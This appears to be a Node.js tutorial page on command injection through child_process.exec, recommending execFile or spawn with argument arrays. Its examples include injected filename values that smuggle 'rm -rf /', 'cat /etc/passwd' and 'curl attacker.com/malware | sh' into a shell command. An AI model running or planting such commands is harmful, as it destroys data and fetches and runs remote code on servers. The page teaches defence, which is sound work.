---
slug: command-injection-risks-in-exec
title: "Command Injection Risks in exec"
topic: concurrency-processes
kind: pitfall
summary: "Never interpolate untrusted user input into child_process.exec shell strings; use execFile or spawn with argument arrays."
tags: [security, command-injection, exec, cve, pitfalls]
related: [child-process-exec-vs-execfile, child-process-spawn-streaming, managing-child-process-lifecycles]
---
> **In one line:** Concatenating user input into shell commands executed by exec enables catastrophic remote command execution (RCE).

## The idea

**Command Injection** is one of the most critical security vulnerabilities in web backends (ranked in the OWASP Top 10). It occurs when untrusted input provided by a user is concatenated directly into a command string passed to a system shell.

When `child_process.exec()` runs, it passes your command string to `/bin/sh -c "<command>"`. System shells interpret special characters like `;`, `|`, `&`, and `$` as command separators:

```bash
# Vulnerable command pattern:
exec("convert " + userFilename + " output.png")

# If an attacker provides:
userFilename = "photo.jpg; rm -rf /; curl attacker.com/malware | sh"

# The shell executes THREE separate commands:
# 1. convert photo.jpg
# 2. rm -rf /
# 3. curl attacker.com/malware | sh
```

## See it

Compare the dangerous shell interpolation with safe argument passing:

```javascript
// Before: Lethal Command Injection Vulnerability (NEVER DO THIS)
import { exec } from 'node:child_process';

function convertUserImageBad(userInput) {
  // Attacker can pass "test.png; cat /etc/passwd"
  exec(`convert ${userInput} out.png`, (err, stdout) => { ... });
}

// After: Completely immune to command injection (RECOMMENDED)
import { execFile } from 'node:child_process';

function convertUserImageGood(userInput) {
  // Arguments passed in an array are never evaluated by a shell!
  // The operating system treats the entire userInput string as a single filename argument.
  execFile('convert', [userInput, 'out.png'], (err, stdout) => {
    if (err) console.error('Conversion failed:', err.message);
  });
}
```

## Go deeper

Why is `execFile` or `spawn` safe?
When you use `execFile('convert', [userInput, 'out.png'])`, Node uses the `execve()` system call directly. The operating system kernel treats the contents of `userInput` strictly as data (a filename argument). Characters like `;` or `|` lose their special shell meaning and cannot execute new commands.

Command injection occurs when untrusted user input is directly concatenated into a shell command string executed by child_process.exec(). An attacker can append shell metacharacters (like ; rm -rf / or && curl malicious.site) to execute arbitrary commands on the host server. Always validate and sanitize inputs, avoid spawning shells, and use child_process.execFile() or spawn() with argument arrays.

## Watch out

- Never use regular expressions or sanitization functions (like replacing `;`) to "clean" shell strings; attackers frequently bypass regex filters using line breaks (`\n`), backticks, or subshells.
- The safest rule: **never use `child_process.exec` with dynamic user input**. Always use `execFile` or `spawn`.

## Remember

- Interpolating user strings into `child_process.exec` causes remote command injection vulnerabilities.
- Always use `execFile` or `spawn` with arguments passed as separate array elements.
- Array arguments bypass the system shell completely and cannot be exploited with shell metacharacters.
